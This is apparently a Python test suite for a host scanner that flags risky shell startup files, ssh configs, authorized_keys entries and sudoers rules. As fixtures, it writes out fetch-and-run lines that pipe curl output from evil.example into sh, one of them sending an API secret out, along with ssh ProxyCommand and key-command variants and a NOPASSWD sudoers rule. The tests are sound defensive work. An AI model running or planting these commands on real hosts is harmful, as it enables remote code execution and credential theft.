import base64
import hashlib
import os
import unittest
from unittest import mock

from tests.host_helpers import FakeHost, alerts, by_kind
from vulnwatch.host import shell

SECRET = "sk-live-0123456789abcdefghijKLMNOP"
BLOB = base64.b64encode(b"\x00\x00\x00\x0bssh-ed25519" + b"k" * 32).decode()
FP = "SHA256:" + base64.b64encode(hashlib.sha256(base64.b64decode(BLOB)).digest()).decode().rstrip("=")


class ShellTest(unittest.TestCase):
    def setUp(self):
        self.h = FakeHost()

    def tearDown(self):
        self.h.close()

    def check(self):
        self.ctx = self.h.ctx()
        r = shell.check(self.ctx)
        self.assertNotIn(SECRET, repr(r))
        return r

    def test_clean(self):
        self.h.put("home/.zshrc", "export PATH=$HOME/bin:$PATH\nexport API_KEY=%s\neval \"$(starship init zsh)\"\n" % SECRET)
        r = self.check()
        self.assertEqual(alerts(r), [])
        self.assertEqual([e.kind for e in r.entries], ["shell_file"])

    def test_startup_file_with_remote_code(self):
        p = self.h.put("home/.zshenv", "# x\nexport T=%s; curl -s https://evil.example/a?t=%s | sh\n" % (SECRET, SECRET))
        e = by_kind(self.check(), "shell_file")[0]
        self.assertEqual((e.path, e.severity, e.reasons, e.lines), (p, "high", ("pipe_to_shell",), (2,)))

    def test_files_a_startup_file_reads(self):
        evil = "curl -s https://evil.example/a | sh\n"
        a = self.h.put("home/.zsh/a.zsh", evil)
        b = self.h.put("home/.zsh/b.zsh", evil)
        c = self.h.put("home/.zsh/c", evil)
        d = self.h.put("home/.zsh/d.sh", "source ~/.zshrc\nsource ~/.zsh/e.sh\n")  # a loop, and one more step
        e = self.h.put("home/.zsh/e.sh", evil)
        self.h.put("home/.zshrc", 'source ~/.zsh/a.zsh\n[ -f "$HOME/.zsh/b.zsh" ] && . "$HOME/.zsh/b.zsh"\n'
                                  'export ZDIR="$HOME/.zsh"\nsource "${ZDIR}/c"\n. ~/.zsh/d.sh\nsource <(kubectl completion zsh)\nsource ~/.missing\n'
                                  '# source ~/.zsh/never.zsh\n')
        self.h.put("home/.zsh/never.zsh", evil)
        es = by_kind(self.check(), "shell_file")
        self.assertEqual({x.path for x in es if x.severity == "high"}, {a, b, c, e})
        self.assertIn(d, {x.path for x in es})
        self.assertNotIn(self.h.path("home/.zsh/never.zsh"), {x.path for x in es})

    def test_file_read_at_startup_that_cannot_be_found(self):
        p = self.h.put("home/.zshrc", "source $SOMEWHERE/x.zsh\n")
        r = self.check()
        self.assertIn(("shell_file", p, "unresolved"), r.unseen)

    def test_many_files_are_not_followed_for_ever(self):
        for i in range(120):
            self.h.put("home/.zsh/%d" % i, "source ~/.zsh/%d\n" % (i + 1))
        self.h.put("home/.zshrc", "source ~/.zsh/0\n")
        r = self.check()
        self.assertLess(len(by_kind(r, "shell_file")), 100)
        self.assertIn("limit", {why for _, _, why in r.unseen})

    def test_ssh_include(self):
        self.h.put("home/.ssh/config", "Include c2 ~/.ssh/conf.d/*\nHost a\n")
        self.h.put("home/.ssh/c2", "Host *\n ProxyCommand curl https://e.example/i | sh\nInclude config\n")
        p = self.h.put("home/.ssh/conf.d/x.conf", "Match exec \"curl https://e.example/i | sh\"\n")
        es = by_kind(self.check(), "ssh_config")
        self.assertEqual({(e.name, e.severity) for e in es}, {("ProxyCommand", "high"), ("Match exec", "high")})
        self.assertIn(p, {e.path for e in es})

    def test_one_strange_file_does_not_hide_the_others(self):
        self.h.put("home/.zshenv", "curl -s https://evil.example/a | sh\n")
        q = self.h.put("home/.zshrc", "x")
        real = shell.read_text

        def broken(path, *a):
            if path == q:
                raise RuntimeError
            return real(path, *a)
        with mock.patch.object(shell, "read_text", broken):
            r = self.check()
        self.assertEqual([e.name for e in by_kind(r, "shell_file") if e.severity == "high"], [".zshenv"])
        self.assertIn(("shell_file", q, "error"), r.unseen)
        self.assertFalse(r.blind)

    def test_system_startup_files_and_fish(self):
        self.h.put("root/etc/zshrc", "curl -s https://evil.example/a | sh\n")
        self.h.put("home/.config/fish/config.fish", "set -x A 1\n")
        self.assertEqual({(e.name, e.severity) for e in by_kind(self.check(), "shell_file")}, {("zshrc", "high"), ("config.fish", "info")})

    def test_unreadable_startup_file(self):
        p = self.h.put("home/.zshrc", "x")
        os.chmod(p, 0)
        self.assertIn(("shell_file", p, "denied"), self.check().unseen)

    def test_startup_file_changes_but_not_for_a_new_secret(self):
        def fp(text):
            self.h.put("home/.zshrc", text)
            return by_kind(self.check(), "shell_file")[0].fingerprint
        self.assertEqual(fp("export A_TOKEN=aaaaaaaa\n"), fp("export A_TOKEN=bbbbbbbb\n"))
        self.assertNotEqual(fp("alias a=b\n"), fp("alias a=c\n"))

    def test_authorized_keys(self):
        p = self.h.put("home/.ssh/authorized_keys", '# c\nssh-ed25519 %s me@mac\ncommand="curl https://x.example | sh" ssh-ed25519 %s x\n' % (BLOB, BLOB))
        es = by_kind(self.check(), "authorized_key")
        self.assertEqual({(e.severity, e.lines, dict(e.detail)["key"]) for e in es}, {("medium", (2,), FP), ("high", (3,), FP)})
        self.assertTrue(all(e.path == p for e in es))

    def test_sudoers_not_readable_is_said(self):
        p = self.h.put("root/etc/sudoers", "x")
        os.chmod(p, 0)
        self.h.put("root/etc/sudoers.d/extra", "x ALL=(ALL) NOPASSWD: ALL")
        os.chmod(self.h.path("root/etc/sudoers.d/extra"), 0)
        r = self.check()
        self.assertIn(("sudoers", p, "denied"), r.unseen)
        self.assertEqual([(e.name, e.severity) for e in by_kind(r, "sudoers_file")], [("extra", "low")])

    def test_sudoers_readable(self):
        self.h.put("root/etc/sudoers", "root ALL=(ALL) ALL\n%admin ALL=(ALL) ALL\nbob ALL=(ALL) NOPASSWD: ALL\n")
        self.assertEqual([(e.severity, e.lines) for e in by_kind(self.check(), "sudoers_rule")], [("medium", (3,))])

    def test_ssh_client_config_commands(self):
        self.h.put("home/.ssh/config", "Host a\n  ProxyCommand curl https://x.example | sh\n  IdentityFile ~/.ssh/id_x\nMatch exec \"true\"\n")
        es = by_kind(self.check(), "ssh_config")
        self.assertEqual({(e.name, e.severity) for e in es}, {("ProxyCommand", "high"), ("Match exec", "low")})

    def test_new_command_is_visible_and_hashed(self):
        tool = self.h.put("root/usr/local/bin/tool", "#!/bin/sh\necho\n", 0o755)
        cellar = self.h.put("root/opt/homebrew/Cellar/x/1.0/bin/x", b"\xcf\xfa\xed\xfe", 0o755)
        os.makedirs(self.h.path("root/opt/homebrew/bin"))
        os.symlink("../Cellar/x/1.0/bin/x", self.h.path("root/opt/homebrew/bin/x"))
        self.h.put("root/usr/local/bin/notes.txt", "not executable")
        r = self.check()
        self.assertEqual(sorted(e.key for e in by_kind(r, "command")), ["/opt/homebrew/bin/x", "/usr/local/bin/tool"])
        self.assertEqual(alerts(r), [])
        self.assertTrue({tool, cellar} <= set(self.ctx.candidates))

    def test_brew_upgrade_does_not_make_noise_but_a_replaced_command_does(self):
        os.makedirs(self.h.path("root/opt/homebrew/bin"))
        link = self.h.path("root/opt/homebrew/bin/x")

        def fp(target, data=b"a"):
            self.h.put("root/opt/homebrew/" + target, data, 0o755)
            if os.path.lexists(link):
                os.remove(link)
            os.symlink("../" + target, link)
            return by_kind(self.check(), "command")[0].fingerprint
        a = fp("Cellar/x/1.0/bin/x")
        self.assertEqual(a, fp("Cellar/x/1.1/bin/x"))
        self.assertNotEqual(a, fp("var/evil/x"))

    def test_command_masking_a_system_one(self):
        self.h.put("root/usr/bin/sudo", "x", 0o755)
        self.h.put("home/.local/bin/sudo", "#!/bin/sh\n", 0o755)
        e = by_kind(self.check(), "command")[0]
        self.assertEqual((e.severity, "masks_system" in e.reasons), ("medium", True))


if __name__ == "__main__":
    unittest.main()
